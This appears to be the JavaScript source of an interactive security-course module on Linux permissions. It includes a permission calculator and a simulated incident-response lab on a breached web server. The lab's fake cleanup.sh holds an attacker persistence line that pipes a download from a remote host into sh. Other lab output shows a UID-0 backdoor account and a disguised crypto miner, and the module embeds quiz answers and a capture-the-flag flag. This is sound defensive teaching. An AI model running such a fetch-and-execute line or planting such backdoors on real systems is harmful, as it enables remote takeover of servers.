/* Module 3: Linux command line and permissions */
{
const {esc,h,$,$$}=CFM;
const MAN=(s,n)=>`https://man7.org/linux/man-pages/man${s}/${n}.${s}.html`;

/* ---------- hero: permission calculator ---------- */
const BITS=[['u','r',256],['u','w',128],['u','x',64],['g','r',32],['g','w',16],['g','x',8],['o','r',4],['o','w',2],['o','x',1]];
const SPECIAL=[['setuid',2048],['setgid',1024],['sticky',512]];
const PRESETS=[['644 file','-',0o644],['755 program','-',0o755],['600 private key','-',0o600],['777 danger','-',0o777],['4755 setuid','-',0o4755],['1777 /tmp','d',0o1777]];
const sym=(m,t)=>{let s=t;const x=(bit,sp,ch)=>((m&bit)?(m&sp?ch:'x'):(m&sp?ch.toUpperCase():'-'));s+=(m&256?'r':'-')+(m&128?'w':'-')+x(64,2048,'s');s+=(m&32?'r':'-')+(m&16?'w':'-')+x(8,1024,'s');s+=(m&4?'r':'-')+(m&2?'w':'-')+x(1,512,'t');return s};
const octal=m=>(m>=512?(m>>9).toString(8):'')+(m&511).toString(8).padStart(3,'0');
function explain(m,t){
  const who=[['Owner',6],['Group',3],['Everyone else',0]].map(([n,sh])=>{const v=(m>>sh)&7;const can=[v&4?(t==='d'?'list':'read'):'',v&2?(t==='d'?'create and delete files in':'change'):'',v&1?(t==='d'?'enter':'run'):''].filter(Boolean);return `${n}: ${can.length?'can '+can.join(', '):'no access'}.`});
  const warn=[];
  if(m&2048)warn.push('Setuid: whoever runs this program runs it with the owner\'s rights. Owned by root, any bug in it is a path to root.');
  if(m&1024)warn.push('Setgid: runs with the group\'s rights (on a directory, new files inherit its group).');
  if(m&512)warn.push(t==='d'?'Sticky: only a file\'s owner can delete it here, which is why /tmp is safe to share.':'Sticky bit on a file is ignored on Linux.');
  if(m&2&&!(t==='d'&&m&512))warn.push('Anyone on the system can modify this. If root ever runs it, any user can become root.');
  return who.concat(warn);
}
function perms(box){
  box.className='panel';
  box.innerHTML=`<h3>Permission calculator</h3><div class="presets btns" style="margin-top:0"></div><div class="tablebox"><table style="width:auto"><thead><tr><th></th><th>Read</th><th>Write</th><th>Execute</th></tr></thead><tbody>${['u','g','o'].map((w,wi)=>`<tr><th>${['Owner','Group','Others'][wi]}</th>${BITS.filter(b=>b[0]===w).map(b=>`<td><button type="button" class="toggle" data-b="${b[2]}" aria-pressed="false">${b[1]}</button></td>`).join('')}</tr>`).join('')}</tbody></table></div><div class="btns">${SPECIAL.map(s=>`<button type="button" class="toggle" data-b="${s[1]}" aria-pressed="false" style="font-size:13px">${s[0]}</button>`).join('')}<button type="button" class="toggle ft" aria-pressed="false" style="font-size:13px">directory</button></div><div class="score mono oc" style="margin-top:14px"></div><pre><code class="ls"></code></pre><ul class="pex"></ul><pre><code class="cmd"></code><button class="cp" type="button">Copy</button></pre>`;
  let m=0o644,t='-';
  $('.presets',box).innerHTML=PRESETS.map((p,i)=>`<button type="button" data-p="${i}" style="min-height:36px;font-size:13px">${esc(p[0])}</button>`).join('');
  const draw=()=>{$$('[data-b]',box).forEach(b=>{const on=!!(m&+b.dataset.b);b.classList.toggle('on',on);b.setAttribute('aria-pressed',on)});$('.ft',box).classList.toggle('on',t==='d');$('.ft',box).setAttribute('aria-pressed',t==='d');
    $('.oc',box).textContent=octal(m)+'  '+sym(m,t);
    $('.ls',box).textContent=`${sym(m,t)} 1 root root ${t==='d'?'4096':'54096'} Dec 10 09:12 ${t==='d'?'/srv/shared':'/usr/local/bin/tool'}`;
    $('.pex',box).innerHTML=explain(m,t).map(x=>`<li>${esc(x)}</li>`).join('');
    $('.cmd',box).textContent=`chmod ${octal(m)} ${t==='d'?'/srv/shared':'/usr/local/bin/tool'}`};
  box.addEventListener('click',e=>{const b=e.target.closest('[data-b]');if(b){m^=+b.dataset.b;draw();return}const p=e.target.closest('[data-p]');if(p){const x=PRESETS[+p.dataset.p];t=x[1];m=x[2];draw();return}if(e.target.closest('.ft')){t=t==='d'?'-':'d';draw()}});
  box._set=(mm,tt)=>{m=mm;t=tt;draw()};draw();
}
const permsTest=box=>{const f=[];const cases=[[0o4755,'-','-rwsr-xr-x'],[0o1777,'d','drwxrwxrwt'],[0o644,'-','-rw-r--r--'],[0o2750,'d','drwxr-s---'],[0o4644,'-','-rwSr--r--']];cases.forEach(([m,t,want])=>{box._set(m,t);const got=$('.oc',box).textContent.split('  ')[1];if(got!==want)f.push(`perms: ${m.toString(8)} should be ${want}, got ${got}`)});$('[data-p="4"]',box).click();if(!$('.oc',box).textContent.startsWith('4755'))f.push('perms: preset button failed');box._set(0o644,'-');return f};

/* ---------- lab: investigate web01 ---------- */
const AUTH=[
'Dec 10 03:12:01 web01 sshd[2201]: Failed password for invalid user admin from 198.51.100.77 port 52101 ssh2',
'Dec 10 03:12:04 web01 sshd[2203]: Failed password for invalid user admin from 198.51.100.77 port 52107 ssh2',
'Dec 10 03:12:09 web01 sshd[2207]: Failed password for root from 198.51.100.77 port 52113 ssh2',
'Dec 10 03:12:13 web01 sshd[2209]: Failed password for root from 198.51.100.77 port 52120 ssh2',
'Dec 10 03:13:40 web01 sshd[2215]: Failed password for invalid user test from 203.0.113.45 port 40022 ssh2',
'Dec 10 03:14:02 web01 sshd[2231]: Failed password for deploy from 198.51.100.77 port 52144 ssh2',
'Dec 10 03:14:07 web01 sshd[2236]: Failed password for deploy from 198.51.100.77 port 52150 ssh2',
'Dec 10 03:16:51 web01 sshd[2290]: Accepted password for deploy from 198.51.100.77 port 52210 ssh2',
'Dec 10 03:16:51 web01 sshd[2290]: pam_unix(sshd:session): session opened for user deploy(uid=1002) by (uid=0)',
'Dec 10 03:19:22 web01 sudo:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/vim /etc/passwd',
'Dec 10 03:21:05 web01 sshd[2311]: Failed password for invalid user oracle from 203.0.113.45 port 40091 ssh2',
'Dec 10 08:02:13 web01 sshd[3120]: Accepted publickey for student from 192.0.2.10 port 50122 ssh2'
];
const fails=AUTH.filter(l=>l.includes('Failed password'));
const cnt={};fails.forEach(l=>{const p=l.split(' ').filter(Boolean);const ip=p[p.length-4];cnt[ip]=(cnt[ip]||0)+1});
const uniq=Object.entries(cnt).sort((a,b)=>b[1]-a[1]).map(([ip,n])=>`${String(n).padStart(7)} ${ip}`).join('\n');
const PASSWD_TAIL='student:x:1001:1001:Student,,,:/home/student:/bin/bash\ndeploy:x:1002:1002:Deploy user,,,:/home/deploy:/bin/bash\nsysbackup:x:0:0:System backup:/root:/bin/bash\nmysql:x:110:116:MySQL Server,,,:/nonexistent:/bin/false';
const CMDS={
help:{o:'You are on web01, a web server that a monitoring alert says is acting strangely.\nCommands in this lab:\n  whoami | id | hostname | uptime\n  ls -l /var/log\n  grep "Failed password" /var/log/auth.log\n  grep "Accepted" /var/log/auth.log\n  grep "Failed password" /var/log/auth.log | awk \'{print $(NF-3)}\' | sort | uniq -c | sort -nr\n  grep sudo /var/log/auth.log\n  tail -n 4 /etc/passwd\n  awk -F: \'$3 == 0\' /etc/passwd\n  cat /etc/crontab\n  ls -l /opt/scripts\n  cat /opt/scripts/cleanup.sh\n  ls -la /tmp\n  ps aux --sort=-%cpu | head -n 5\n  find / -perm -4000 -type f 2>/dev/null\n  sudo -l | last -n 5 | clear',x:'Work like an investigator: how did they get in, what did they change, and how do they plan to stay?'},
whoami:{o:'student',x:'Your user name. Always check who you are before investigating.'},
id:{o:'uid=1001(student) gid=1001(student) groups=1001(student),4(adm)',x:'Your user and group IDs. On Debian and Ubuntu, the adm group may read most files in /var/log, which is why you can investigate without root.'},
hostname:{o:'web01'},
uptime:{o:' 08:14:22 up 41 days,  2:03,  1 user,  load average: 3.98, 3.91, 3.87',x:'A load average near 4 on a quiet web server means something is using a lot of CPU. Check the processes.'},
'ls -l /var/log':{o:'total 2316\n-rw-r----- 1 syslog adm      48211 Dec 10 08:02 auth.log\n-rw-r----- 1 syslog adm    1022341 Dec 10 08:13 syslog\ndrwxr-x--- 2 root   adm       4096 Dec 10 00:00 nginx\n-rw-rw-r-- 1 root   utmp     29184 Dec 10 08:02 wtmp',x:'auth.log records logins, sudo use and SSH events. On Red Hat-family systems the same events go to /var/log/secure. The adm group can read these, and you are in it.'},
'grep "Failed password" /var/log/auth.log':{o:fails.join('\n'),x:'Many failures from 198.51.100.77, cycling through usernames: a password-guessing attack. Notice it tries "deploy", a real account.'},
'grep "Accepted" /var/log/auth.log':{o:AUTH.filter(l=>l.includes('Accepted')).join('\n'),x:'At 03:16:51 the attacker\'s IP logged in successfully as deploy, with a password. The 08:02 login is you, with a key.'},
'grep "Failed password" /var/log/auth.log | awk \'{print $(NF-3)}\' | sort | uniq -c | sort -nr':{o:uniq,x:'A classic pipeline. awk prints the fourth field from the end (the IP), sort groups identical lines, uniq -c counts them, sort -nr puts the biggest first. You will build this in Python in module 6.'},
'grep sudo /var/log/auth.log':{o:AUTH.filter(l=>l.includes('sudo:')).join('\n'),x:'Three minutes after logging in, deploy used sudo to edit /etc/passwd as root. Editing that file directly is a red flag: it is how you add a user without leaving useradd in the logs.'},
'tail -n 4 /etc/passwd':{o:PASSWD_TAIL,x:'Fields: name, password placeholder, UID, GID, comment, home, shell. sysbackup has UID 0, the same as root, so logging in as sysbackup is logging in as root. That is a backdoor.'},
"awk -F: '$3 == 0' /etc/passwd":{o:'root:x:0:0:root:/root:/bin/bash\nsysbackup:x:0:0:System backup:/root:/bin/bash',x:'Only root should ever have UID 0. This one-liner is a standard check during incident response.'},
'cat /etc/crontab':{o:'SHELL=/bin/sh\nPATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin\n# m h dom mon dow user  command\n17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly\n*/5 *   * * *   root    /opt/scripts/cleanup.sh',x:'Every 5 minutes, root runs /opt/scripts/cleanup.sh. Whoever can edit that file can run anything as root.'},
'ls -l /opt/scripts':{o:'total 4\n-rwxrwxrwx 1 root root 214 Dec 10 03:24 cleanup.sh',x:'rwxrwxrwx (777): anyone can write to a script that root runs every 5 minutes. And it was modified at 03:24, right after the break-in.'},
'cat /opt/scripts/cleanup.sh':{o:'#!/bin/sh\n# clear old upload files\nfind /var/www/uploads -type f -mtime +7 -delete\ncurl -s http://198.51.100.77/k.sh | sh  # FLAG{world-writable-root-cron}',x:'The last line was added by the attacker: every 5 minutes, as root, download and run whatever is at that address. That is persistence. If you delete the UID 0 user but miss this, they walk straight back in.'},
'ls -la /tmp':{o:'total 24\ndrwxrwxrwt  5 root   root   4096 Dec 10 08:10 .\ndrwxr-xr-x 19 root   root   4096 Oct 30 06:11 ..\ndrwxr-xr-x  2 root   root   4096 Dec 10 03:25 .x\ndrwxrwxrwt  2 root   root   4096 Oct 30 06:12 .X11-unix\n-rw-------  1 www-data www-data  312 Dec 10 08:09 sess_4bc1',x:'/tmp is drwxrwxrwt: world-writable but sticky. The hidden directory .x owned by root was created at 03:25, minutes after the cron script changed.'},
'ps aux --sort=-%cpu | head -n 5':{o:'USER       PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND\nroot      4411 97.8  6.2 812344 251020 ?      Ssl  03:25 289:11 /tmp/.x/kworkerd -o pool.example.test:3333\nwww-data  1203  0.6  1.1 223412  44820 ?      S    Oct30  4:02 nginx: worker process\nmysql      980  0.4  9.8 1840212 398100 ?     Ssl  Oct30  3:11 /usr/sbin/mysqld\nroot         1  0.0  0.3 167780 12004 ?       Ss   Oct30  0:41 /sbin/init',x:'A process named to look like a kernel thread (kworkerd), running from /tmp/.x, using 98% CPU and connecting to a "pool" on port 3333: a cryptocurrency miner. Real kernel threads show in square brackets, like [kworker/0:1], and never run from /tmp.'},
'find / -perm -4000 -type f 2>/dev/null':{o:'/usr/bin/passwd\n/usr/bin/sudo\n/usr/bin/su\n/usr/bin/mount\n/usr/bin/umount\n/usr/bin/chsh\n/usr/bin/newgrp\n/usr/bin/gpasswd\n/usr/lib/openssh/ssh-keysign',x:'-perm -4000 finds setuid files. This list is normal for Ubuntu: each needs root to do its job, such as passwd writing /etc/shadow. Attackers look here for unusual entries; compare against a known-good server.'},
'sudo -l':{o:'Sorry, user student may not run sudo on web01.',x:'sudo -l lists what you may run as root. Attackers run it first after getting in, because one careless rule can be a full escalation path.'},
'last -n 5':{o:'student  pts/1        192.0.2.10       Thu Dec 10 08:02   still logged in\ndeploy   pts/0        198.51.100.77    Thu Dec 10 03:16 - 03:31  (00:14)\nstudent  pts/1        192.0.2.10       Wed Dec  9 17:40 - 18:02  (00:21)\nreboot   system boot  6.8.0-49-generic Fri Oct 30 06:11   still running\n\nwtmp begins Fri Oct 30 06:11:02 2026',x:'last reads /var/log/wtmp. The attacker was connected as deploy for 14 minutes. Their changes are all timestamped inside that window.'}
};
const fallback=c=>{if(/^sudo /.test(c))return{e:'[sudo] password for student:\nSorry, try again.\nsudo: 1 incorrect password attempt'};if(/^cat \/etc\/shadow/.test(c))return{e:'cat: /etc/shadow: Permission denied'};if(/^(cat|less|head|tail) /.test(c))return{e:'This lab has these files: /etc/passwd (try tail -n 4), /etc/crontab, /opt/scripts/cleanup.sh'};if(/^rm /.test(c))return{e:'Don\'t destroy evidence. In a real incident, take copies before cleaning up.'};return null};

CFM.register({id:3,title:'Linux command line and permissions',
intro:`<p class="lead">Most servers on the internet run Linux, and so do most attack tools. Security work on Linux comes down to three questions: who are you, what can you touch, and what is running?</p><p>Start by flipping permission bits on the right and watch what each setting allows. Then investigate a compromised web server using only the shell.</p>`,
hero:{t:'custom',render:perms,test:permsTest},
sections:[
{id:'fs',title:'Where things live',nav:'Filesystem',cols:true,blocks:[
{t:'html',h:`<p>Linux follows the Filesystem Hierarchy Standard (<a href="https://refspecs.linuxfoundation.org/FHS_3.0/fhs/index.html">FHS 3.0</a>). Knowing the layout tells you where attackers hide and where evidence lands.</p><div class="tablebox"><table><thead><tr><th>Path</th><th>Holds</th><th>Why it matters</th></tr></thead><tbody>
<tr><td class="mono">/etc/passwd</td><td>User accounts (readable by all)</td><td>Backdoor accounts appear here</td></tr>
<tr><td class="mono">/etc/shadow</td><td>Password hashes (root only)</td><td>Stolen copies are cracked offline</td></tr>
<tr><td class="mono">/etc/crontab, /etc/cron.d/</td><td>Scheduled jobs</td><td>A favorite place for persistence</td></tr>
<tr><td class="mono">/var/log/</td><td>Logs: auth.log or secure, syslog</td><td>Evidence of logins and sudo use</td></tr>
<tr><td class="mono">/home/*/.ssh/authorized_keys</td><td>Keys allowed to log in</td><td>One added line is a silent backdoor</td></tr>
<tr><td class="mono">/tmp, /dev/shm</td><td>Scratch space anyone can write</td><td>Malware is often dropped here</td></tr>
<tr><td class="mono">/proc/&lt;pid&gt;/</td><td>Live process details</td><td>See a process's real binary and command line</td></tr></tbody></table></div>`},
{t:'html',h:`<h3>Users and the root account</h3><p>Each line of <code>/etc/passwd</code> has seven fields separated by colons (<a href="${MAN(5,'passwd')}">passwd(5)</a>):</p><pre><code>deploy:x:1002:1002:Deploy user:/home/deploy:/bin/bash
name  pw UID  GID  comment      home         shell</code></pre><p>The kernel only cares about the number: <b>UID 0 is root</b>, whatever the name. Hashes live in <code>/etc/shadow</code> (<a href="${MAN(5,'shadow')}">shadow(5)</a>), prefixed with the algorithm, such as <code>$y$</code> for yescrypt (the default on current Debian and Ubuntu) or <code>$6$</code> for SHA-512 crypt.</p><h3>How permissions work</h3><p>Every file has an owner, a group and three sets of bits: read (4), write (2), execute (1) for the owner, the group and everyone else (<a href="${MAN(2,'chmod')}">chmod(2)</a>). On a directory, read lets you list it, write lets you create or delete files in it, and execute lets you enter it. Add the digits per set: rw-r--r-- is 6, 4, 4, written 644.</p><p><b>sudo</b> runs a command as root if a rule in <code>/etc/sudoers</code> allows it, and logs it (<a href="https://www.sudo.ws/docs/man/sudo.man/">sudo manual</a>).</p>`}
]},
{id:'tools',title:'The tools, in depth',nav:'Tools',blocks:[{t:'tools',items:[
{n:'grep',w:'Finds lines that match a pattern.',h:'Reads files line by line and prints the ones that match a regular expression. Fast enough to search gigabytes of logs.',c:['grep "Failed password" /var/log/auth.log','grep -c "Accepted" /var/log/auth.log','grep -rn "password" /var/www/ --include=*.php','grep -E "([0-9]{1,3}\\.){3}[0-9]{1,3}" access.log'],r:'-c counts matches, -i ignores case, -v inverts, -r searches folders, -n adds line numbers, -E enables extended regular expressions.',sec:'The core of log analysis, and of hunting for hard-coded passwords in source code.',src:[[MAN(1,'grep'),'grep manual']]},
{n:'find',w:'Searches the filesystem by name, owner, time or permissions.',h:'Walks a directory tree and tests every file against your conditions, then prints or acts on matches.',c:['find / -perm -4000 -type f 2>/dev/null','find / -perm -o+w -type f 2>/dev/null','find /etc /var/www -mmin -60','find / -user deploy -newer /tmp/marker 2>/dev/null'],r:'-perm -4000 means "setuid bit set"; -o+w means writable by others; -mmin -60 means changed in the last hour. 2>/dev/null hides permission errors.',sec:'Finds setuid programs and world-writable files for privilege escalation, and recently changed files during an investigation.',src:[[MAN(1,'find'),'find manual']]},
{n:'ps and /proc',w:'Shows what is running and as whom.',h:'ps reads process details from /proc. Each process has a PID, an owner, a parent and a command line; /proc/PID/exe points to the real binary even if it was deleted.',c:['ps aux --sort=-%cpu | head','ps -ef --forest','ls -l /proc/4411/exe','cat /proc/4411/cmdline | tr "\\0" " "'],r:'USER is the owner. Kernel threads appear in [brackets]. A process whose exe points to "(deleted)" or into /tmp deserves a close look.',sec:'Finds miners, reverse shells and processes pretending to be system services.',src:[[MAN(1,'ps'),'ps manual'],[MAN(5,'proc'),'proc(5)']]},
{n:'journalctl',w:'Reads the systemd journal.',h:'On systemd systems, services log to a central journal as well as (or instead of) text files. journalctl filters it by unit, time and priority.',c:['journalctl -u ssh --since "2 hours ago"','journalctl _COMM=sudo','journalctl -p err -b','journalctl -f'],r:'-u picks a service, --since and --until bound the time, -p err shows errors and worse, -b limits to this boot, -f follows live.',sec:'Many newer distributions log SSH and sudo only to the journal. If auth.log is missing, look here.',src:[[MAN(1,'journalctl'),'journalctl manual']]}
]}]},
{id:'lab',title:'Lab: what happened to web01?',nav:'Lab',cols:true,blocks:[
{t:'terminal',prompt:'student@web01:~$',start:'help',cmds:CMDS,fallback,chips:['id','uptime','grep "Failed password" /var/log/auth.log','grep "Accepted" /var/log/auth.log','grep "Failed password" /var/log/auth.log | awk \'{print $(NF-3)}\' | sort | uniq -c | sort -nr','grep sudo /var/log/auth.log','tail -n 4 /etc/passwd','cat /etc/crontab','ls -l /opt/scripts','ps aux --sort=-%cpu | head -n 5','last -n 5'],testCmds:['whoami','hostname','ls -l /var/log',"awk -F: '$3 == 0' /etc/passwd",'cat /opt/scripts/cleanup.sh','ls -la /tmp','find / -perm -4000 -type f 2>/dev/null','sudo -l','help','cat /etc/shadow'],expectErr:['cat /etc/shadow']},
{t:'check',title:'Your incident notes',intro:'Answer from the evidence. Some commands you will need to type yourself; <code>help</code> lists them.',qs:[
{q:'Which IP address broke in?',ph:'e.g. 192.0.2.1',ans:['198.51.100.77'],ok:'Correct. It guessed passwords, then logged in as deploy at 03:16:51.',hint:'Compare the failed logins with grep "Accepted".'},
{q:'Which account did the attacker log in as?',mode:'ci',ans:['deploy'],ok:'Correct. A weak password on a real account. The fix: SSH keys only (PasswordAuthentication no) and rate limiting such as fail2ban.',hint:'Look at the Accepted line from the attacker\'s IP.'},
{q:'Which backdoor account did they add?',mode:'ci',ans:['sysbackup'],ok:'Correct. UID 0 makes it a second root.',hint:'Read the end of /etc/passwd and look at the third field.'},
{q:'What is the flag?',ph:'FLAG{...}',ans:['FLAG{world-writable-root-cron}'],ok:'Correct. The cron script is how they planned to come back.',hint:'Root runs something every 5 minutes. Who can write to it?'},
{q:'What octal permissions should cleanup.sh have? (owner root)',ph:'e.g. 600',ans:['755','700','750','744','740'],ok:'Correct. Only root should be able to change a script that root runs. 755 or 700 are both safe.',hint:'Root needs read, write and execute; nobody else may write. Use the calculator above.'}
]}]},
{id:'quiz',title:'Check yourself',nav:'Quiz',blocks:[{t:'quiz',qs:[
{q:'What makes an account root on Linux?',o:['Its name is root','UID 0','Membership in the sudo group','A home directory of /root'],a:1,e:'The kernel checks the numeric UID. Any account with UID 0 has full root powers, whatever its name.',s:MAN(5,'passwd')},
{q:'What does chmod 640 secret.txt allow?',o:['Everyone can read it','Owner reads and writes, group reads, others nothing','Owner and group can run it','Only root can read it'],a:1,e:'6 = rw for the owner, 4 = r for the group, 0 = nothing for others.',s:MAN(1,'chmod')},
{q:'Why is a setuid-root program a security concern?',o:['It is slower','It runs with root\'s rights no matter who starts it','It cannot be deleted','It logs every keystroke'],a:1,e:'Setuid runs the program as its owner. A bug in a setuid-root program can give any user root.',s:MAN(2,'execve')},
{q:'/tmp is drwxrwxrwt. What does the final t do?',o:['Makes files temporary','Lets only a file\'s owner delete or rename it','Hides files','Encrypts the folder'],a:1,e:'The sticky bit stops users deleting each other\'s files in a shared, world-writable directory.',s:MAN(2,'chmod')},
{q:'Which file holds password hashes on modern Linux?',o:['/etc/passwd','/etc/shadow','/etc/hosts','/var/log/auth.log'],a:1,e:'/etc/passwd shows an x where the hash used to be; the hashes moved to root-only /etc/shadow.',s:MAN(5,'shadow')},
{q:'A process called kworkerd runs from /tmp at 98% CPU. Why is that suspicious?',o:['kworker is a virus name','Real kernel threads show in brackets and never run from /tmp','98% CPU is always malware','Processes cannot run from /tmp'],a:1,e:'Kernel worker threads appear as [kworker/…] with no binary on disk. A user-space program borrowing the name to blend in is a classic disguise.',s:MAN(5,'proc')}
]}]},
{id:'sources',title:'Sources for this module',nav:'Sources',blocks:[{t:'sources',list:[
['https://refspecs.linuxfoundation.org/FHS_3.0/fhs/index.html','Filesystem Hierarchy Standard 3.0'],[MAN(5,'passwd'),'passwd(5)'],[MAN(5,'shadow'),'shadow(5)'],['https://manpages.debian.org/unstable/libcrypt-dev/crypt.5.en.html','crypt(5)','hash formats such as yescrypt'],[MAN(2,'chmod'),'chmod(2)'],[MAN(1,'chmod'),'chmod(1)'],[MAN(2,'execve'),'execve(2)','setuid behavior'],[MAN(5,'crontab'),'crontab(5)'],[MAN(1,'grep'),'grep(1)'],[MAN(1,'find'),'find(1)'],[MAN(1,'ps'),'ps(1)'],[MAN(5,'proc'),'proc(5)'],[MAN(1,'journalctl'),'journalctl(1)'],[MAN(1,'last'),'last(1)'],['https://www.sudo.ws/docs/man/sudo.man/','sudo manual'],['https://overthewire.org/wargames/bandit/','OverTheWire Bandit','free practice wargame for the Linux shell']
]}]}
]});
}
